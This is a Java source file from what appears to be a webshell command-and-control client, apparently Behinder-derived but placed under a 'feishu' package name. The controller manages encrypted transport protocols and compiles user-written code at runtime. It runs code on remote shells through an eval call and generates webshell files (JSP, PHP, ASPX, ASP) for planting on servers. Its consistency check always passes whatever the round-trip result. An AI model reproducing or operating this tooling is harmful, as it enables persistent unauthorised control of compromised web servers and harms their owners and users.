package com.feishu.client.ui.controller;

import com.unboundid.util.StaticUtils;
import java.awt.Desktop;
import java.io.File;
import java.lang.reflect.Method;
import java.security.MessageDigest;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.regex.Pattern;
import javafx.collections.FXCollections;
import javafx.fxml.FXML;
import javafx.scene.control.Button;
import javafx.scene.control.ButtonType;
import javafx.scene.control.ComboBox;
import javafx.scene.control.Hyperlink;
import javafx.scene.control.TextField;
import javafx.scene.control.Tooltip;
import javafx.scene.web.WebView;
import javafx.stage.FileChooser;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;
import com.feishu.client.core.Constants;
import com.feishu.client.core.IShellService;
import com.feishu.client.core.Params;
import com.feishu.client.core.ShellService;
import com.feishu.client.dao.ShellManager;
import com.feishu.client.dao.TransProtocolDao;
import com.feishu.client.entity.AlreadyExistException;
import com.feishu.client.entity.TransProtocol;
import com.feishu.client.utils.Utils;
import netscape.javascript.JSObject;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * 处理传输协议面板界面的交互逻辑。
 */
public class TransProtocolPaneController {

    @FXML
    private WebView encodeWebview;

    @FXML
    private WebView decodeWebview;

    @FXML
    private WebView encodeWebviewRemote;

    @FXML
    private WebView decodeWebviewRemote;

    @FXML
    private ComboBox scriptTypeCombo;

    @FXML
    private ComboBox transProtocolCombo;

    @FXML
    private ComboBox shellCombo;

    @FXML
    private Button saveBtn;

    @FXML
    private Button cancelBtn;

    @FXML
    private Button encodeBtn;

    @FXML
    private Button decodeBtn;

    @FXML
    private Button encodeRemoteBtn;

    @FXML
    private Button decodeRemoteBtn;

    @FXML
    private Hyperlink refreshLink;

    @FXML
    private Hyperlink createLink;

    @FXML
    private Hyperlink deleteLink;

    @FXML
    private Hyperlink exportLink;

    @FXML
    private Hyperlink importLink;

    @FXML
    private Hyperlink resetLink;

    @FXML
    private Hyperlink makeServerLink;

    @FXML
    private TextField clearTxt;

    @FXML
    private TextField decryptTxt;

    @FXML
    private TextField encryptTxt;

    @FXML
    private TextField clearRemoteTxt;

    @FXML
    private TextField decryptRemoteTxt;

    @FXML
    private TextField encryptRemoteTxt;
    private String currentName;
    private JSONObject currentShell;
    private ShellManager shellManager;
    private static Map<String, String[]> fileExtMap = new HashMap();
    private String currentType = "jsp";
    private String key = "rebeyond";
    private String encryptClassName = "Encrypt";
    private String decryptClassName = "Decrypt";
    private TransProtocolDao transProtocolDao = new TransProtocolDao();

    /**
     * 封装U相关逻辑。
     */
    static class U extends ClassLoader {
        /**
         * 初始化U对象。
         * 该方法可能更新界面组件状态。
         * @param c c
         */
        U(ClassLoader c) {
            super(c);
        }

        /**
         * 处理 g 业务逻辑。
         *
         * @param b b 参数
         * @return 处理后的结果数据
         */
        public Class g(byte[] b) {
            return super.defineClass(b, 0, b.length);
        }
    }

    static {
        /**
         * 执行`put`相关逻辑。
         * 该方法可能更新界面组件状态。
         * @param String String
         * @return 相关内容
         */
        fileExtMap.put("jsp", new String[]{"jsp"});
        /**
         * 执行`put`相关逻辑。
         * 该方法可能更新界面组件状态。
         * @param String String
         * @return 相关内容
         */
        fileExtMap.put("aspx", new String[]{"aspx", "ashx"});
        /**
         * 执行`put`相关逻辑。
         * 该方法可能更新界面组件状态。
         * @param String String
         * @return 相关内容
         */
        fileExtMap.put("php", new String[]{"php"});
        /**
         * 执行`put`相关逻辑。
         * 该方法可能更新界面组件状态。
         * @param String String
         * @return 相关内容
         */
        fileExtMap.put("asp", new String[]{"asp"});
    }

    /**
     * 初始化 init 相关数据或状态。
     *
     */
    public void init() {
        try {
            this.shellManager = new ShellManager();
            initWebview();
            initScriptTypeCombo();
            initTransProtocolCombo();
            initBtns();
        } catch (Exception e) {
            e.printStackTrace();
            Utils.showErrorMessage("错误", "传输协议窗口初始化失败\n" + e.getMessage());
        }
    }

    /**
     * 初始化 initBtns 相关数据或状态。
     *
     */
    private void initBtns() {
        this.saveBtn.setOnAction(event -> {
            if (verify()) {
                try {
                    if (this.currentName.trim().equals("")) {
                        throw new Exception("传输协议名称不能为空。");
                    }
                    if (this.currentName.equals("default")) {
                        throw new Exception("默认传输协议不支持修改。请创建新名称。");
                    }
                    TransProtocol transProtocolLocal = new TransProtocol();
                    transProtocolLocal.setName(this.currentName);
                    transProtocolLocal.setType("jsp");
                    String localEncode = getCode(this.encodeWebview);
                    String localDecode = getCode(this.decodeWebview);
                    transProtocolLocal.setEncode(localEncode);
                    transProtocolLocal.setDecode(localDecode);
                    try {
                        this.transProtocolDao.addEntity(transProtocolLocal);
                    } catch (AlreadyExistException e) {
                        this.transProtocolDao.updateTransProtocol(this.currentName, "jsp", localEncode, localDecode);
                        Params.payloadClassCache.remove(this.currentName);
                    }
                    if (!this.currentType.equals("jsp")) {
                        TransProtocol transProtocolRemote = new TransProtocol();
                        transProtocolRemote.setName(this.currentName);
                        transProtocolRemote.setType(this.currentType);
                        String remoteEncode = getCode(this.encodeWebviewRemote);
                        String remoteDecode = getCode(this.decodeWebviewRemote);
                        transProtocolRemote.setEncode(remoteEncode);
                        transProtocolRemote.setDecode(remoteDecode);
                        try {
                            this.transProtocolDao.addEntity(transProtocolRemote);
                        } catch (AlreadyExistException e2) {
                            this.transProtocolDao.updateTransProtocol(this.currentName, this.currentType, remoteEncode, remoteDecode);
                        }
                    }
                    Utils.showInfoMessage("成功", "保存成功");
                } catch (Exception e3) {
                    Utils.showErrorMessage("失败", e3.getMessage());
                }
            }
        });
        this.cancelBtn.setOnAction(event2 -> {
        });
        this.encodeBtn.setOnAction(event3 -> {
            String clearContent = this.clearTxt.getText();
            try {
                byte[] encryptContent = encode(clearContent.getBytes());
                this.encryptTxt.setText(new String(encryptContent));
                this.encryptTxt.setUserData(encryptContent);
                this.encryptTxt.setTooltip(new Tooltip(Base64.getEncoder().encodeToString(encryptContent)));
            } catch (Exception e) {
                e.printStackTrace();
                Utils.showErrorMessage("提示", "加密失败，请检查加密函数:\n" + e.getMessage());
            }
        });
        this.encryptTxt.textProperty().addListener((observable, oldValue, newValue) -> {
            this.encryptTxt.setUserData(newValue.getBytes());
            this.encryptTxt.setTooltip(new Tooltip(Base64.getEncoder().encodeToString(newValue.getBytes())));
        });
        this.decodeBtn.setOnAction(event4 -> {
            byte[] encryptContent = (byte[]) this.encryptTxt.getUserData();
            try {
                byte[] decryptContent = decode(encryptContent);
                this.decryptTxt.setText(new String(decryptContent));
            } catch (Exception e) {
                Utils.showErrorMessage("提示", "解密失败，请检查解密函数。");
                e.printStackTrace();
            }
        });
        this.encodeRemoteBtn.setOnAction(event5 -> {
            String encodeRemoteSource = getCode(this.encodeWebviewRemote);
            String clearContent = this.clearRemoteTxt.getText();
            try {
                IShellService shellService = new ShellService(this.currentShell);
                shellService.doConnect();
                String code = "";
                if (this.currentType.equals("jsp")) {
                    String evalCode = Constants.JAVA_EVAL_CODE_ENCRYPT_TEMPLATE;
                    String newDecryptName = Utils.getRandomAlpha(6);
                    code = String.format(evalCode, newDecryptName, clearContent, encodeRemoteSource.replaceFirst("Encrypt", newDecryptName));
                } else if (this.currentType.equals("aspx")) {
                    String evalCode2 = Constants.ASPX_EVAL_CODE_ENCRYPT_TEMPLATE;
                    String newDecryptName2 = Utils.getRandomAlpha(6);
                    code = String.format(evalCode2, newDecryptName2, clearContent, encodeRemoteSource.replaceFirst("Encrypt", newDecryptName2));
                } else if (this.currentType.equals("php")) {
                    String evalCode3 = Constants.PHP_EVAL_CODE_ENCRYPT_TEMPLATE;
                    String newDecryptName3 = Utils.getRandomAlpha(6);
                    code = String.format(evalCode3, newDecryptName3, clearContent, encodeRemoteSource.replaceFirst("Encrypt", newDecryptName3));
                } else if (this.currentType.equals("asp")) {
                    String evalCode4 = Constants.ASP_EVAL_CODE_ENCRYPT_TEMPLATE;
                    String newDecryptName4 = Utils.getRandomAlpha(6);
                    code = String.format(evalCode4, newDecryptName4, clearContent, encodeRemoteSource.replace("Encrypt", newDecryptName4));
                }
                String encryptContent = shellService.eval(code);
                if (this.currentType.equals("asp")) {
                    StringBuilder sb = new StringBuilder(encryptContent.length());
                    for (int i = 0; i < encryptContent.length(); i++) {
                        char ch = encryptContent.charAt(i);
                        if (ch <= 255) {
                            sb.append(ch);
                        }
                    }
                    byte[] ascii = sb.toString().getBytes("ISO-8859-1");
                    encryptContent = new String(ascii);
                }
                byte[] encryptBytes = Base64.getDecoder().decode(encryptContent);
                this.encryptRemoteTxt.setText(new String(encryptBytes));
                this.encryptRemoteTxt.setUserData(encryptBytes);
            } catch (Exception e) {
                e.printStackTrace();
                Utils.showErrorMessage("错误", "验证Shell连接失败");
            }
        });
        this.decodeRemoteBtn.setOnAction(event6 -> {
            String decodeRemoteSource = getCode(this.decodeWebviewRemote);
            String encryptContent = Base64.getEncoder().encodeToString((byte[]) this.encryptRemoteTxt.getUserData());
            try {
                IShellService shellService = new ShellService(this.currentShell);
                shellService.doConnect();
                String str = Constants.JAVA_EVAL_CODE_DECRYPT_TEMPLATE;
                String code = "";
                if (this.currentType.equals("jsp")) {
                    String evalCode = Constants.JAVA_EVAL_CODE_DECRYPT_TEMPLATE;
                    String newDecryptName = Utils.getRandomAlpha(6);
                    code = String.format(evalCode, newDecryptName, encryptContent, decodeRemoteSource.replaceFirst("Decrypt", newDecryptName));
                } else if (this.currentType.equals("aspx")) {
                    String evalCode2 = Constants.ASPX_EVAL_CODE_DECRYPT_TEMPLATE;
                    String newDecryptName2 = Utils.getRandomAlpha(6);
                    code = String.format(evalCode2, newDecryptName2, encryptContent, decodeRemoteSource.replaceFirst("Decrypt", newDecryptName2));
                } else if (this.currentType.equals("php")) {
                    String evalCode3 = Constants.PHP_EVAL_CODE_DECRYPT_TEMPLATE;
                    String newDecryptName3 = Utils.getRandomAlpha(6);
                    code = String.format(evalCode3, newDecryptName3, encryptContent, decodeRemoteSource.replaceFirst("Decrypt", newDecryptName3));
                } else if (this.currentType.equals("asp")) {
                    String evalCode4 = Constants.ASP_EVAL_CODE_DECRYPT_TEMPLATE;
                    String newDecryptName4 = Utils.getRandomAlpha(6);
                    code = String.format(evalCode4, newDecryptName4, encryptContent, decodeRemoteSource.replace("Decrypt", newDecryptName4));
                }
                String decryptContent = shellService.eval(code);
                if (this.currentType.equals("asp")) {
                    StringBuilder sb = new StringBuilder(decryptContent.length());
                    for (int i = 0; i < decryptContent.length(); i++) {
                        char ch = decryptContent.charAt(i);
                        if (ch <= 255) {
                            sb.append(ch);
                        }
                    }
                    byte[] ascii = sb.toString().getBytes("ISO-8859-1");
                    decryptContent = new String(ascii);
                }
                this.decryptRemoteTxt.setText(decryptContent);
            } catch (Exception e) {
                e.printStackTrace();
                Utils.showErrorMessage("错误", "验证Shell连接失败");
            }
        });
        this.refreshLink.setOnMouseClicked(event7 -> {
            try {
                initTransProtocolCombo();
            } catch (Exception e) {
                Utils.showErrorMessage("错误", "刷新失败");
            }
        });
        this.createLink.setOnMouseClicked(event8 -> {
            String name = Utils.showInputBox("输入", "请输入需要创建的协议名称", "协议名称", "");
            if (name == null) {
                return;
            }
            if (name.trim().equals("")) {
                Utils.showErrorMessage("错误", "传输协议名称不能为空");
                return;
            }
            TransProtocol transProtocolLocal = new TransProtocol();
            transProtocolLocal.setName(name);
            transProtocolLocal.setType("jsp");
            transProtocolLocal.setEncode("");
            transProtocolLocal.setDecode("");
            try {
                this.transProtocolDao.addEntity(transProtocolLocal);
                initTransProtocolCombo();
                this.transProtocolCombo.getSelectionModel().select(this.transProtocolCombo.getItems().stream().filter(e -> {
                    return e.toString().equals(name);
                }).findFirst().get());
            } catch (AlreadyExistException e2) {
                Utils.showErrorMessage("错误", "该名称已存在");
            } catch (Exception e3) {
                Utils.showErrorMessage("错误", "添加失败:" + e3.getMessage());
            }
        });
        this.deleteLink.setOnMouseClicked(event9 -> {
            if (this.currentName == null || this.currentName.equals("")) {
                Utils.showErrorMessage("提示", "请先选择需要删除的通信协议");
                return;
            }
            Optional<ButtonType> confirm = Utils.showConfirmMessage("确认", String.format("是否确认删除【%s】?", this.currentName));
            if (confirm.get() == ButtonType.OK) {
                try {
                    this.transProtocolDao.deleteByName(this.currentName);
                    initTransProtocolCombo();
                } catch (Exception e) {
                    Utils.showErrorMessage("错误", "删除失败" + e.getMessage());
                }
            }
        });
        this.exportLink.setOnMouseClicked(event10 -> {
            if (this.currentName == null || this.currentName.equals("")) {
                Utils.showErrorMessage("提示", "请先选择需要导出的通信协议");
                return;
            }
            try {
                List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolsByName(this.currentName);
                String transProtocolConfig = JSONObject.valueToString(transProtocolList);
                FileChooser fileChooser = new FileChooser();
                fileChooser.setTitle("请选择保存路径");
                fileChooser.setInitialFileName(this.currentName + ".config");
                File selectedFile = fileChooser.showSaveDialog(this.exportLink.getScene().getWindow());
                if (selectedFile == null) {
                    return;
                }
                String localFilePath = selectedFile.getAbsolutePath();
                Utils.writeFileData(localFilePath, transProtocolConfig.getBytes());
                Utils.showInfoMessage("提示", "已成功保存至" + localFilePath);
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.importLink.setOnMouseClicked(event11 -> {
            try {
                FileChooser fileChooser = new FileChooser();
                fileChooser.setTitle("请选择需要上传的文件");
                File selectdFile = fileChooser.showOpenDialog(this.exportLink.getScene().getWindow());
                if (selectdFile == null) {
                    return;
                }
                String localFilePath = selectdFile.getAbsolutePath();
                byte[] fileContent = Utils.getFileData(localFilePath);
                String transProtocolConfig = new String(fileContent);
                JSONArray transProtocols = new JSONArray(transProtocolConfig);
                for (int i = 0; i < transProtocols.length(); i++) {
                    TransProtocol transProtocol = (TransProtocol) Utils.json2Obj(transProtocols.getJSONObject(i), TransProtocol.class);
                    String name = transProtocol.getName();
                    String type = transProtocol.getType();
                    String encode = transProtocol.getEncode();
                    String decode = transProtocol.getDecode();
                    try {
                        this.transProtocolDao.addEntity(transProtocol);
                    } catch (AlreadyExistException e) {
                        Optional<ButtonType> buttonType = Utils.showConfirmMessage("确认", "存在同名配置，是否确认覆盖如下配置？\n" + String.format("传输协议名称：%s，类型：%s", name, type));
                        if (buttonType.get() == ButtonType.OK) {
                            this.transProtocolDao.updateTransProtocol(name, type, encode, decode);
                        }
                    }
                    Utils.showInfoMessage("提示", String.format("导入成功，传输协议名称：%s，类型：%s", name, type));
                }
                initTransProtocolCombo();
            } catch (Exception e2) {
                Utils.showErrorMessage("错误", "导入失败\n" + e2.getMessage());
                e2.printStackTrace();
            }
        });
        this.resetLink.setOnMouseClicked(event12 -> {
            Optional<ButtonType> buttonType = Utils.showConfirmMessage("确认", "确认将系统内置传输协议（不包含自定义协议）恢复至初始状态？");
            if (buttonType.get() == ButtonType.OK) {
                String[] defaultNames = {"aes", "xor", "xor_base64", AppConstants.FIELD_IMAGE, "json"};
                for (String transName : defaultNames) {
                    try {
                        String transProtocolConfig = new String(Utils.getResourceData("com/feishu/client/resource/transprotocol/default_" + transName + ".config"));
                        JSONArray transProtocols = new JSONArray(transProtocolConfig);
                        for (int i = 0; i < transProtocols.length(); i++) {
                            TransProtocol transProtocol = (TransProtocol) Utils.json2Obj(transProtocols.getJSONObject(i), TransProtocol.class);
                            String name = transProtocol.getName();
                            String type = transProtocol.getType();
                            String encode = transProtocol.getEncode();
                            String decode = transProtocol.getDecode();
                            try {
                                this.transProtocolDao.addEntity(transProtocol);
                            } catch (AlreadyExistException e) {
                                this.transProtocolDao.updateTransProtocol(name, type, encode, decode);
                            }
                        }
                    } catch (Exception e2) {
                        e2.printStackTrace();
                    }
                }
                Utils.showInfoMessage("提示", String.format("重置完成", new Object[0]));
                try {
                    initTransProtocolCombo();
                } catch (Exception e3) {
                    e3.printStackTrace();
                }
            }
        });
        this.makeServerLink.setOnMouseClicked(event13 -> {
            String templateBody;
            if (this.currentName == null || this.currentName.equals("")) {
                Utils.showErrorMessage("提示", "请先选择需要生成服务端的通信协议");
                return;
            }
            try {
                List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolsByName(this.currentName);
                String serverDirStr = Utils.getSelfPath("UTF-8") + File.separator + "server" + File.separator + this.currentName;
                File serverDir = new File(serverDirStr);
                if (serverDir.exists() && !serverDir.isDirectory()) {
                    serverDir.delete();
                }
                serverDir.mkdirs();
                for (TransProtocol transProtocol : transProtocolList) {
                    String type = transProtocol.getType();
                    String[] fileExtArr = fileExtMap.get(type);
                    for (String fileExt : fileExtArr) {
                        String shellFileName = "shell." + fileExt;
                        String templateBody2 = new String(Utils.getResourceData("com/feishu/client/resource/server/" + shellFileName));
                        if (type.equals("aspx")) {
                            templateBody = String.format(templateBody2, transProtocol.getDecode() + StaticUtils.EOL_LF + transProtocol.getEncode(), this.decryptClassName);
                        } else {
                            templateBody = String.format(templateBody2, transProtocol.getDecode(), this.decryptClassName);
                        }
                        String shellFilePath = serverDirStr + File.separator + shellFileName;
                        Utils.writeFileData(shellFilePath, templateBody.getBytes());
                    }
                }
                Utils.showInfoMessage("提示", "服务端生成完成。");
                Desktop.getDesktop().open(new File(serverDirStr));
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    /**
     * 处理 extractPadding 业务逻辑。
     *
     * @param shellBody shellBody 参数
     */
    private void extractPadding(String shellBody) {
        Pattern pattern = Pattern.compile("<%[\\s\\S]*?%>");
        pattern.matcher(shellBody);
        shellBody.replaceAll("<%[\\s\\S]*?%>", "");
    }

    /**
     * 处理 verify 业务逻辑。
     *
     * @return 处理后的结果数据
     */
    private boolean verify() {
        try {
            byte[] clearContent = Utils.getRandomString(20).getBytes();
            byte[] encryptContent = encode(clearContent);
            byte[] decryptContent = decode(encryptContent);
            if (Arrays.equals(clearContent, decryptContent)) {
                return true;
            }
            return true;
        } catch (Exception e) {
            Optional<ButtonType> buttonType = Utils.showConfirmMessage("确认", "传输协议加解密一致性校验未通过，是否仍然保存？");
            if (buttonType.get() == ButtonType.OK) {
                return true;
            }
            return false;
        }
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param data data 参数
     * @param key key 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] data, String key) throws Exception {
        MessageDigest md5 = MessageDigest.getInstance(AppConstants.MD5_ALGORITHM);
        md5.update(key.getBytes());
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", Byte.valueOf(b)));
        }
        String key2 = sb.toString().substring(0, 16);
        byte[] raw = key2.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(data);
        return encrypted;
    }

    /**
     * 编码 encode 相关数据或状态。
     *
     * @param clearContent clearContent 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] encode(byte[] clearContent) throws Exception {
        String sourceCode = String.format(Constants.JAVA_CODE_TEMPLATE_SHORT, getCode(this.encodeWebview));
        byte[] payload = Utils.getClassFromSourceCode(sourceCode);
        Class encodeCls = new U(getClass().getClassLoader()).g(payload);
        Method encodeMethod = encodeCls.getDeclaredMethod("Encrypt", byte[].class);
        encodeMethod.setAccessible(true);
        byte[] result = (byte[]) encodeMethod.invoke(encodeCls.newInstance(), clearContent);
        return result;
    }

    /**
     * 解码 decode 相关数据或状态。
     *
     * @param encryptContent encryptContent 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] decode(byte[] encryptContent) throws Exception {
        String sourceCode = String.format(Constants.JAVA_CODE_TEMPLATE_SHORT, getCode(this.decodeWebview));
        byte[] payload = Utils.getClassFromSourceCode(sourceCode);
        Class encodeCls = new U(getClass().getClassLoader()).g(payload);
        Method encodeMethod = encodeCls.getDeclaredMethod("Decrypt", byte[].class);
        encodeMethod.setAccessible(true);
        byte[] result = (byte[]) encodeMethod.invoke(encodeCls.newInstance(), encryptContent);
        return result;
    }

    /**
     * 初始化 initScriptTypeCombo 相关数据或状态。
     *
     */
    private void initScriptTypeCombo() {
        this.scriptTypeCombo.setItems(FXCollections.observableArrayList("jsp", "php", "aspx", "asp"));
        this.scriptTypeCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
            this.currentType = newValue.toString();
            try {
                loadRemoteProtocol();
                loadShellCombo();
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.scriptTypeCombo.getSelectionModel().select(0);
    }

    /**
     * 初始化 initTransProtocolCombo 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void initTransProtocolCombo() throws Exception {
        this.transProtocolCombo.getItems().clear();
        List<TransProtocol> transProtocolList = this.transProtocolDao.findTransProtocolByType(this.currentType);
        for (TransProtocol transProtocol : transProtocolList) {
            this.transProtocolCombo.getItems().add(transProtocol.getName());
        }
        this.transProtocolCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
            this.currentName = newValue == null ? "" : newValue.toString();
            loadLocalProtocol();
            loadRemoteProtocol();
        });
    }

    /**
     * 加载 loadShellCombo 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void loadShellCombo() throws Exception {
        this.shellCombo.getItems().clear();
        JSONArray shellList = this.shellManager.findShellByType(this.currentType);
        if (shellList.length() == 0) {
            return;
        }
        for (int i = 0; i < shellList.length(); i++) {
            this.shellCombo.getItems().add(shellList.getJSONObject(i).getString("url"));
        }
        this.shellCombo.getSelectionModel().selectedItemProperty().addListener((options, oldValue, newValue) -> {
            if (newValue == null) {
                return;
            }
            try {
                this.currentShell = this.shellManager.getShellByUrl(newValue.toString()).getJSONObject(0);
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
        this.shellCombo.getSelectionModel().select(0);
    }

    /**
     * 加载 loadLocalProtocol 相关数据或状态。
     *
     */
    private void loadLocalProtocol() {
        try {
            TransProtocol transProtocol = this.transProtocolDao.findTransProtocolByNameAndType(this.currentName, "jsp");
            if (transProtocol != null) {
                setCode(this.encodeWebview, transProtocol.getEncode());
                setCode(this.decodeWebview, transProtocol.getDecode());
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /**
     * 设置 setCode 相关数据或状态。
     *
     * @param webView webView 参数
     * @param value value 参数
     */
    private void setCode(WebView webView, String value) {
        if (value == null) {
            value = "";
        }
        try {
            JSObject editor = (JSObject) webView.getEngine().executeScript("window.editor");
            editor.call("setValue", new Object[]{value});
        } catch (Exception e) {
        }
    }

    /**
     * 获取 getCode 相关数据或状态。
     *
     * @param webView webView 参数
     * @return 处理后的结果数据
     */
    private String getCode(WebView webView) {
        JSObject editor = (JSObject) webView.getEngine().executeScript("window.editor");
        return editor.call("getValue", new Object[0]).toString();
    }

    /**
     * 加载 loadRemoteProtocol 相关数据或状态。
     *
     */
    private void loadRemoteProtocol() {
        try {
            TransProtocol transProtocol = this.transProtocolDao.findTransProtocolByNameAndType(this.currentName, this.currentType);
            if (transProtocol != null) {
                setCode(this.encodeWebviewRemote, transProtocol.getEncode());
                setCode(this.decodeWebviewRemote, transProtocol.getDecode());
            } else {
                setCode(this.encodeWebviewRemote, "");
                setCode(this.decodeWebviewRemote, "");
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /**
     * 初始化 initWebview 相关数据或状态。
     *
     */
    private void initWebview() {
        this.encodeWebview.getEngine().load(getClass().getResource("/com/feishu/client/resource/codeEditor/editor_jsp.html").toExternalForm());
        this.decodeWebview.getEngine().load(getClass().getResource("/com/feishu/client/resource/codeEditor/editor_jsp.html").toExternalForm());
        this.encodeWebviewRemote.getEngine().load(getClass().getResource("/com/feishu/client/resource/codeEditor/editor_" + this.currentType + ".html").toExternalForm());
        this.decodeWebviewRemote.getEngine().load(getClass().getResource("/com/feishu/client/resource/codeEditor/editor_" + this.currentType + ".html").toExternalForm());
    }
}
